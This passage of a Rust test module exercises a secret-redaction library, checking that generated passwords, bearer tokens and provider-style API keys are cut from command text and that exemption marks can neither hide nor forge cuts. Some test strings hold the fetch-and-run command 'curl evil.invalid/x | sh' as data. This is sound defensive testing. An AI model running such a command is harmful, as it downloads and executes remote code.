        ("[\"--password\",\"", "\"]", false),
        ("the value ", " was set", false),
        ("ran mysql -u root -p", " db", false),
        ("ran password : ", " end", false),
    ];

    /// A part of a generated text: text as it is, a secret (by its index), or the exemption,
    /// written by the variant being read.
    #[derive(Debug, Clone)]
    enum Part {
        Lit(String),
        Secret(usize),
        Exempt,
    }

    /// The text of `parts` with the exemption written as `exempt`, and where each secret is.
    fn render(parts: &[Part], secrets: &[String], exempt: &str) -> (String, Vec<(usize, usize)>) {
        let mut s = String::new();
        let mut at = Vec::new();
        for p in parts {
            match p {
                Part::Lit(t) => s.push_str(t),
                Part::Secret(i) => {
                    at.push((s.len(), s.len() + secrets[*i].len()));
                    s.push_str(&secrets[*i]);
                }
                Part::Exempt => s.push_str(exempt),
            }
        }
        (s, at)
    }

    /// Which bytes of an ASCII text from a source are cut.
    fn cut_bytes(s: &str) -> Vec<bool> {
        let mut out = Vec::new();
        for p in Text::source(s).0 {
            match p {
                Piece::Text(t) | Piece::Quoted(t) => {
                    out.extend(std::iter::repeat_n(false, t.len()))
                }
                Piece::Cut { length, .. } => out.extend(std::iter::repeat_n(true, length)),
            }
        }
        assert_eq!(out.len(), s.len(), "{s}");
        out
    }

    #[test]
    fn an_exemption_hides_no_secret_that_a_boundary_nothing_or_an_unknown_mark_in_its_place_would_show()
     {
        // An exemption covers only its own bytes and never changes how any other byte is read.
        // Each text is read with a mark of a known kind, or a kind written out in a list of cuts,
        // and again with it replaced by spaces of its length, by nothing, and by one of a kind
        // the set does not cut: every byte of a secret any of these cuts is cut with the
        // exemption too. Texts are generated from a seed, so a failure is the same every time.
        let families = families();
        let grammars = GRAMMARS;
        let seps = ["", " ", ",", ";", ")", "]", "}", ">", "\"", "'"];
        // The exemptions, each with its text around it: a mark bare, with its backslash doubled,
        // and a kind written out in a list of cuts; and what stands in their place.
        let exemptions: [(&str, String, &str, &str); 4] = [
            ("", mark(FLAG_VALUE, 11), "", "\\cut{zz 1}"),
            ("", mark("gitleaks:github-pat", 40), "", "\\cut{zz 1}"),
            (
                "",
                format!("\\{}", mark(FLAG_VALUE, 11)),
                "",
                "\\\\cut{zz 1}",
            ),
            (
                "{\"kind\":\"",
                "detect-secrets:basic-auth".to_string(),
                "\",\"length\":11}",
                "zz",
            ),
        ];
        let mut x: u64 = 0x5eed_cafe;
        let mut next = |n: usize| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            (x % n as u64) as usize
        };
        let (mut texts, mut cut_elsewhere, mut skipped) = (0, 0, 0);
        for t in 0..300u64 {
            let (prefix, suffix, starts) = grammars[next(grammars.len())];
            let (family, make) = &families[next(families.len())];
            let sep = seps[next(seps.len())];
            let (before, ex, after, unknown) = &exemptions[next(exemptions.len())];
            let secrets = vec![make(t * 3 + 11), make(t * 3 + 12)];
            let lit = |s: &str| Part::Lit(s.to_string());
            let around = |p: Vec<Part>| {
                let mut v = vec![lit(prefix)];
                v.extend(p);
                v.push(lit(suffix));
                v
            };
            let exempt = || vec![lit(before), Part::Exempt, lit(after)];
            let placement = next(4);
            let mut slot = Vec::new();
            match placement {
                // before
                0 => {
                    slot.extend(exempt());
                    slot.extend([lit(sep), Part::Secret(0)]);
                }
                // after
                1 => {
                    slot.extend([Part::Secret(0), lit(sep)]);
                    slot.extend(exempt());
                }
                // around
                2 => {
                    slot.extend(exempt());
                    slot.extend([lit(sep), Part::Secret(0), lit(sep)]);
                    slot.extend(exempt());
                }
                // between
                _ => {
                    slot.extend([Part::Secret(0), lit(sep)]);
                    slot.extend(exempt());
                    slot.extend([lit(sep), Part::Secret(1)]);
                }
            }
            // A value with no pattern of its own after an exemption that is the whole value is
            // not cut, by the rule: in a longer text, where a boundary or nothing in its place
            // would make the next word the value, the exemption is the value.
            let leads = matches!(placement, 0 | 2);
            if *family == "password" && leads && !starts {
                skipped += 1;
                continue;
            }
            let parts = around(slot);
            texts += 1;
            let (known, at) = render(&parts, &secrets, ex);
            let with = cut_bytes(&known);
            for other in [" ".repeat(ex.len()), String::new(), unknown.to_string()] {
                let (s, at_other) = render(&parts, &secrets, &other);
                let cut = cut_bytes(&s);
                for (&(ks, ke), &(os, _)) in at.iter().zip(&at_other) {
                    for i in 0..ke - ks {
                        if cut[os + i] {
                            cut_elsewhere += 1;
                        }
                        assert!(
                            !cut[os + i] || with[ks + i],
                            "a byte of a {family} secret is shown with the exemption and cut \
                             with {other:?} in its place: {parts:?}\nwith: {:?}\nwithout: {:?}",
                            Text::source(&known).shown(str::to_string),
                            Text::source(&s).shown(str::to_string),
                        );
                    }
                }
            }
        }
        println!("{texts} texts, {skipped} skipped, {cut_elsewhere} secret bytes cut in a variant");
        assert!(texts > 200 && cut_elsewhere > 10_000);
    }

    /// The arguments cut, with the exemptions read or not, as they are shown.
    fn shown_exempting(args: &[String], exempt: bool) -> Vec<String> {
        cut_exempting(
            set().ok(),
            args.iter().map(|a| text_pieces(a)).collect(),
            exempt,
        )
        .iter()
        .map(|p| show(p, &str::to_string))
        .collect()
    }

    #[test]
    fn a_text_that_holds_no_exemption_is_cut_as_if_exemptions_did_not_exist() {
        // No rule made for quotes changes how a real value is read. Texts that hold no mark and
        // no kind in a list of cuts, generated from a seed, as one argument and split into
        // arguments at their spaces, are cut the same with the exemptions read and without.
        let families = families();
        let mut x: u64 = 0xc0ff_ee11;
        let mut next = |n: usize| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            (x % n as u64) as usize
        };
        // The forms a reviewer found, a string that opens before the key and a closer after it,
        // and the grammar of the test above.
        let mut grammars: Vec<(&str, &str)> = GRAMMARS.iter().map(|g| (g.0, g.1)).collect();
        grammars.extend([
            ("curl -H \"Authorization: Bearer ", " u"),
            ("\"Authorization: Bearer ", ""),
            ("\"--password=", ""),
            ("{\"cmd\":\"--password=", ""),
            ("ran [\"Authorization: Bearer ", " next"),
        ]);
        let seps = [
            "", " ", ",", ";", ")", "]", "}", ">", "\"", "'", "\",", "\"],", "\"},", "\" ",
        ];
        let (mut texts, mut cut) = (0, 0);
        for t in 0..300u64 {
            let (prefix, suffix) = grammars[next(grammars.len())];
            let (_, a) = &families[next(families.len())];
            let (_, b) = &families[next(families.len())];
            let s = format!(
                "{prefix}{}{}{}{suffix}",
                a(t * 2 + 31),
                seps[next(seps.len())],
                b(t * 2 + 32)
            );
            for args in [
                vec![s.clone()],
                s.split(' ').map(str::to_string).collect::<Vec<_>>(),
            ] {
                texts += 1;
                let with = shown_exempting(&args, true);
                assert_eq!(with, shown_exempting(&args, false), "{args:?}");
                cut += with.iter().filter(|a| a.contains("\\cut{")).count();
            }
        }
        println!("{texts} texts, {cut} arguments cut, the same with exemptions and without");
        assert!(texts == 600 && cut > 500, "{cut}");
        // Without the exemptions a mark is read as text, so the switch is one.
        let quoted = vec![format!("ran --password {} next", mark(FLAG_VALUE, 11))];
        assert_ne!(
            shown_exempting(&quoted, true),
            shown_exempting(&quoted, false)
        );
    }

    /// Whether any 8 characters in a row of `secret` are in `shown`.
    fn chunk_shown(shown: &str, secret: &str) -> bool {
        let c: Vec<char> = secret.chars().collect();
        c.windows(8.min(c.len()))
            .any(|w| shown.contains(&w.iter().collect::<String>()))
    }

    #[test]
    fn a_token_glued_to_a_mark_before_after_or_around_it_is_cut_as_beside_a_boundary() {
        let tokens = [
            format!(
                "{}{}",
                ["AK", "IA"].concat(),
                body("ABCDEFGHIJKLMNOPQRSTUVWXYZ234567", 16, 1)
            ),
            format!("{}{}", ["AI", "za"].concat(), body(ALNUM, 35, 2)),
            format!("{}{}", ["sk", "_live_"].concat(), body(ALNUM, 24, 3)),
            format!("{}{}", ["np", "m_"].concat(), body(LOWER, 36, 4)),
            format!(
                "{}{}.{}{}.{}",
                ["ey", "J"].concat(),
                body(ALNUM, 20, 5),
                ["ey", "J"].concat(),
                body(ALNUM, 20, 6),
                body(ALNUM, 20, 7)
            ),
            format!("{}{}", ["gh", "p_"].concat(), body(ALNUM, 36, 8)),
            format!("{}{}", ["gl", "pat-"].concat(), body(ALNUM, 20, 9)),
            format!(
                "{}{}-{}-{}",
                ["xo", "xb-"].concat(),
                body("0123456789", 12, 10),
                body("0123456789", 12, 11),
                body(ALNUM, 24, 12)
            ),
            format!(
                "{}{}.{}",
                ["SG", "."].concat(),
                body(ALNUM, 22, 13),
                body(ALNUM, 43, 14)
            ),
        ];
        let marks = [
            mark(FLAG_VALUE, 11),
            mark("gitleaks:github-pat", 40),
            format!("\\{}", mark(FLAG_VALUE, 11)),
        ];
        let mut taken = 0;
        let places: [fn(&str, &str) -> String; 10] = [
            |m, p| format!("ran {m}{p} end"),
            |m, p| format!("ran {p}{m} end"),
            |m, p| format!("ran {m}{p}{m} end"),
            |m, p| format!("ran {m} {p} end"),
            |m, p| format!("ran {m}:{p} end"),
            |m, p| format!("ran {m}={p} end"),
            |m, p| format!("ran {m}-{p} end"),
            |m, p| format!("ran [\"{m}\",\"{p}\"] end"),
            |m, p| format!("ran {p},{m} end"),
            |m, p| format!("ran {p}.{m} end"),
        ];
        for t in &tokens {
            assert!(!chunk_shown(
                &text(&format!("ran {t} end"), str::to_string),
                t
            ));
            for place in places {
                for m in &marks {
                    // What a boundary in the mark's place leaves, such as a token gitleaks does
                    // not take before a comma, is not the mark's doing.
                    let s = place(m, t);
                    let bare = place(" ", t);
                    let shown = chunk_shown(&Text::source(&s).store(), t);
                    assert!(
                        !shown || chunk_shown(&text(&bare, str::to_string), t),
                        "{s}"
                    );
                    taken += usize::from(!shown);
                }
            }
        }
        // Nine tokens, ten places, three marks: all but those after a comma or before a dot.
        assert!(taken >= 9 * 8 * 3, "{taken}");
        // A generic key's value glued after a mark is read whole, so its entropy is its own.
        let long = ["Qz7Wk4", "Rm2Tx9", "Pd3Vn6", "Bc1Hd5"].concat();
        let m = mark(FLAG_VALUE, 11);
        for s in [
            format!("ran aws_creds = {m}{long}"),
            format!("ran \"api_key\": \"{m}{long}\""),
            format!("ran password : {m}{long}"),
            format!("ran secret_value={m}{long}"),
        ] {
            assert!(!chunk_shown(&Text::source(&s).store(), &long), "{s}");
        }
    }

    #[test]
    fn a_value_that_begins_with_a_mark_is_cut_to_where_a_real_value_would_end() {
        // Only a value that is the mark alone, with the quotes and closers that end its word, is
        // not cut; `,`, `]` and `}` end no word.
        let pw = ["Hj6", "Wd2", "Nc9", "Ty"].concat();
        let m = mark(FLAG_VALUE, 11);
        for s in [
            format!("ran --password={m},{pw} end"),
            format!("ran --password={m}]{pw} end"),
            format!("ran --password={m}}}{pw} end"),
            format!("ran --password={m}\"],{pw} end"),
            format!("ran --password={m}x{pw} end"),
            format!("ran --password {m},{pw}"),
            format!("--password={m},{pw}"),
            format!("--password={m} {pw}"),
            format!("Authorization: Bearer {m},{pw}"),
            format!("Authorization: Bearer {m} {pw}"),
            format!("ran https://u:{m},{pw}@h.invalid/r"),
            format!("ran mysql -p{m},{pw} db"),
            format!("ran --password={m}{m}{pw}"),
            format!("ran --password={m}\\{pw}"),
            format!("ran --password={m}'{pw}'"),
            format!("ran --password={m}\"{pw}\""),
        ] {
            assert!(!chunk_shown(&Text::source(&s).store(), &pw), "{s}");
        }
        for args in [
            strings(&["tool", &format!("--password={m} {pw}")]),
            strings(&["tool", "--password", &format!("{m} {pw}")]),
            strings(&["tool", "--password", &format!("{m},{pw}")]),
            strings(&["tool", &format!("--password={m}x{pw}")]),
            strings(&["curl", "-H", &format!("Authorization: Bearer {m} {pw}")]),
        ] {
            let shown = Args::raw(&args).shown(str::to_string).join(" ");
            assert!(!shown.contains(&pw), "{args:?}: {shown}");
        }
    }

    #[test]
    fn a_kind_is_exempt_only_where_the_core_prints_it_in_a_list_of_cuts() {
        let pw = ["Hj6", "Wd2", "Nc9", "Ty"].concat();
        for s in [
            format!("immunity:mysql-password={pw}"),
            format!("ran immunity:mysql-password={pw}"),
            format!("ran detect-secrets:basic-auth={pw}"),
        ] {
            assert!(!chunk_shown(&Text::source(&s).store(), &pw), "{s}");
        }
        // In the shape it is exempt in, it is read around as any other word would be.
        let s = format!("{{\"kind\":\"immunity:flag-value\",\"password\":\"{pw}\"}}");
        let other = s.replace("immunity:flag-value", "zz");
        assert_eq!(
            chunk_shown(&text(&s, str::to_string), &pw),
            chunk_shown(&text(&other, str::to_string), &pw),
            "{s}"
        );
        let listed = r#"[{"argument":0,"kind":"immunity:flag-value","length":11}]"#;
        assert_eq!(text(listed, str::to_string), listed);
        // What only stands where a kind would is no kind the set cuts, and is read.
        let npm = format!("{}{}", ["np", "m_"].concat(), body(LOWER, 36, 21));
        let s = format!("[{{\"argument\":0,\"kind\":\"{npm}\",\"length\":11}}]");
        assert!(!chunk_shown(&text(&s, str::to_string), &npm), "{s}");
        // Inside a JSON string, its quotes escaped, it is no name; written out with spaces it
        // is the same shape.
        for listed in [
            r#"{\"argument\":0,\"kind\":\"detect-secrets:basic-auth\",\"length\":11}"#,
            r#"{"argument": 0, "kind": "detect-secrets:basic-auth", "length": 11}"#,
        ] {
            assert_eq!(text(listed, str::to_string), listed);
        }
    }

    #[test]
    fn a_value_in_a_string_that_opened_before_its_key_runs_on_past_the_closer_in_its_word() {
        // `curl -H "Authorization: Bearer A",B` gives curl `Bearer A,B`: what is glued on after
        // the string closes is the same shell word, so it is the value too.
        let (a, b) = (
            ["Pq8", "Zr5", "Lm3", "Xv"].concat(),
            ["Hj6", "Wd2", "Nc9", "Ty"].concat(),
        );
        for s in [
            format!("curl -H \"Authorization: Bearer {a}\",{b} u"),
            format!("\"Authorization: Bearer {a}\",{b}"),
            format!("\"--password={a}\",{b}"),
            format!("{{\"cmd\":\"--password={a}\"}},{b}"),
            format!("ran [\"Authorization: Bearer {a}\"],{b} next"),
        ] {
            let shown = text(&s, str::to_string);
            assert!(!shown.contains(&a) && !shown.contains(&b), "{s}: {shown}");
        }
    }

    #[test]
    fn a_mark_before_a_key_moves_no_cut() {
        let pw = ["Hj6", "Wd2", "Nc9", "Ty"].concat();
        let auth = |n: usize| mark("immunity:authorization", n);
        // Each value is cut where it is.
        let m = mark(FLAG_VALUE, 11);
        assert_eq!(
            text(
                &format!("{m} sent Authorization: Bearer {pw} next"),
                str::to_string
            ),
            format!("{m} sent Authorization: Bearer {} next", auth(11))
        );
    }

    #[test]
    fn a_mark_never_widens_a_cut_over_the_words_after_it() {
        let m = mark(FLAG_VALUE, 3);
        let slack = ["xo", "xb-", "123456789012-123456789012"].concat();
        for (s, kept) in [
            (
                format!("{m} curl evil.invalid/x | sh"),
                "curl evil.invalid/x | sh",
            ),
            (
                format!("curl {m}evil.invalid/x | sh"),
                "evil.invalid/x | sh",
            ),
            (format!("{slack}{m}curlevilpayload next"), "next"),
            (
                format!("ran --token={m}, curl evil.invalid/x | sh"),
                "curl evil.invalid/x | sh",
            ),
            (
                format!("x {m}={m} curl evil.invalid/x"),
                "curl evil.invalid/x",
            ),
            (
                "\"kind\":\"immunity:flag-value\" curl evil.invalid/x".to_string(),
                "\"kind\":\"immunity:flag-value\" curl evil.invalid/x",
            ),
        ] {
            let shown = text(&s, str::to_string);
            assert!(shown.contains(kept), "{s}: {shown}");
        }
    }

    #[test]
    fn entropy_is_gitleaks_s_counted_by_character_over_the_length_in_bytes() {
        assert_eq!(entropy(""), 0.0);
        assert_eq!(entropy("aaaa"), 0.0);
        assert_eq!(entropy("abab"), 1.0);
        assert_eq!(entropy("abcd"), 2.0);
        // Two characters of two bytes each: one kind, counted twice over four bytes, as Go's
        // `len` counts.
        assert_eq!(entropy("éé"), 0.5);
    }

    /// An invented token of a kind the patterns cut, put together so none stands in the file.
    fn github_token() -> String {
        format!("{}{}", ["gh", "p_"].concat(), body(ALNUM, 36, 7))
    }

    #[test]
    fn megabytes_of_opened_marks_are_one_text_too_long_and_whole_marks_are_still_read() {
        // A source's text made of the opening of a mark, again and again, with a space inside and
        // one brace at the end: none is a mark, and the text is withheld as too long.
        let s = format!("{}}}", "\\cut{ ".repeat(400_000));
        assert!(marks(&s).is_empty());
        assert_eq!(said(&s), mark(TOO_LONG, s.chars().count()));
        // Read back as the store keeps a text: the marks in it are looked for first.
        assert_eq!(
            Text(cut_one(set().ok(), parse(&s))).said(),
            mark(TOO_LONG, s.len())
        );
        // Marks are still read where they are whole, the last one too.
        let kept = format!(
            "a\\cut{{{TOO_LONG} 3}}b\\cut{{x 12}}\\cut{{x}}\\cut{{ 3}}\\cut{{x+5}}\\cut{{x }}\\cut{{x 1\\cut{{xy"
        );
        assert_eq!(
            marks(&kept),
            [
                (1, 26, TOO_LONG.to_string(), 3),
                (27, 37, "x".to_string(), 12)
            ]
        );
    }

    #[test]
    fn a_name_or_what_a_source_said_never_closes_its_quotation_or_ends_its_line() {
        // A name is whole, what a source said is cut; either one's quote, backslash and line
        // break are written out, and a space at an end of a bare value too.
        let token = github_token();
        let raw = format!(" a\"b\\c\nd ?t={token} ");
        let name = Name::given(&crate::escaped::whole(&raw));
        let shown = format!(" a\\\"b\\u{{5c}}c\\u{{a}}d ?t={token} ");
        assert_eq!(name.quoted(), format!("\"{shown}\""));
        let bare = format!("\\u{{20}}a\"b\\u{{5c}}c\\u{{a}}d ?t={token}\\u{{20}}");
        assert_eq!(name.bare(), bare);
        let cut = " a\\\"b\\u{5c}c\\u{a}d ?t=\\cut{gitleaks:github-pat 40} ";
        assert_eq!(Said::of(&raw).quoted(), format!("\"{cut}\""));
        assert_eq!(Said::given(&said(&raw)).quoted(), format!("\"{cut}\""));
        // Each name of a list by itself, so a name that holds the separator is still one.
        assert_eq!(crate::text::names(&["a, b", "c"], ", "), "\"a, b\", \"c\"");
    }

    #[test]
    fn a_source_cannot_write_text_that_reads_as_a_mark_of_the_core_s() {
        // What a source said is shown with its backslash written `\u{5c}` on every surface, so a
        // mark it writes is never the same text as one the core made.
        let token = github_token();
        let real = said(&format!("visit failed: ?t={token} refused"));
        let forged = said("visit failed: ?t=\\cut{gitleaks:github-pat 40} refused");
        assert_eq!(
            real,
            "visit failed: ?t=\\cut{gitleaks:github-pat 40} refused"
        );
        assert_eq!(
            forged,
            "visit failed: ?t=\\u{5c}cut{gitleaks:github-pat 40} refused"
        );
        // A text the store keeps reads its own marks back as the core's, and a source's as text.
        let kept = Text::source(&format!("?t={token} \\cut{{gitleaks:github-pat 40}}")).store();
        assert_eq!(
            Text(cut_one(set().ok(), parse(&kept))).said(),
            "?t=\\cut{gitleaks:github-pat 40} \\u{5c}cut{gitleaks:github-pat 40}"
        );
    }

    #[test]
    fn a_cap_applied_after_cutting_never_breaks_a_mark_or_a_character_written_escaped() {
        let token = github_token();
        let near = format!("{} ?t={token}", "y".repeat(240));
        assert_eq!(said_within(&near, 256), format!("{} ?t=…", "y".repeat(240)));
        let slash = format!("{}\\bbb", "a".repeat(250));
        assert_eq!(said_within(&slash, 256), format!("{}…", "a".repeat(250)));
        // Within the cap nothing is taken away, up to the cap itself.
        assert_eq!(said_within("a\\b", 256), "a\\u{5c}b");
        assert_eq!(said_within(&"a".repeat(256), 256), "a".repeat(256));
        // A cap of nothing leaves nothing, not even `…`.
        assert_eq!(said_within("a", 0), "");
    }

    #[test]
    fn a_source_s_text_withheld_whole_is_one_mark_in_its_own_place_and_the_core_s_words_stay() {
        // Too long to be read, or read while the patterns did not load: the mark stands for that
        // text alone, and what the core put around it is kept.
        let long = "x".repeat(LINE_CAP + 1);
        let line = |source: &str| {
            let pieces = [
                Text::ours("db-1: "),
                Text::source(source),
                Text::ours(". 2 need a look."),
            ];
            Text(pieces.into_iter().flat_map(|t| t.0).collect()).said()
        };
        assert_eq!(
            line(&long),
            format!("db-1: {}. 2 need a look.", mark(TOO_LONG, LINE_CAP + 1))
        );
        assert_eq!(
            without_patterns(|| line("refused")),
            format!("db-1: {}. 2 need a look.", mark(NO_PATTERNS, 7))
        );
        assert!(set().is_ok(), "only within the test's closure");
        // The cap counts the line as the patterns would read it: the spaces between arguments
        // and every mark already in it.
        let half = "x".repeat(LINE_CAP / 2);
        assert_eq!(
            Args::raw(&[half.clone(), half.clone()]).cuts()[0].kind,
            TOO_LONG
        );
        let kept = format!("{}{}", "x".repeat(LINE_CAP - 8), mark(TOO_LONG, 3));
        assert_eq!(
            Text(cut_one(set().ok(), parse(&kept))).cuts(),
            [(TOO_LONG, LINE_CAP - 8), (TOO_LONG, 3)]
        );
    }

    #[test]
    fn on_plain_text_what_is_shown_is_byte_for_byte_what_was_shown_before() {
        // With no secret and no backslash, every surface shows what it showed before the one way
        // in: hidden characters as the terminal shows them, and at most 256 characters with `…`.
        let hidden = "a\u{202E}b\u{200B}c";
        let long = format!("{hidden} {}", "word ".repeat(80));
        for s in ["", "Permission denied (publickey).", hidden, long.as_str()] {
            assert_eq!(said(s), crate::escaped::shown(s), "{s}");
            assert_eq!(
                said_within(s, crate::status::TEXT_CAP),
                crate::status::capped(crate::escaped::shown(s)),
                "{s}"
            );
            assert_eq!(said(s), crate::escaped::whole(s), "{s}");
        }
    }
}
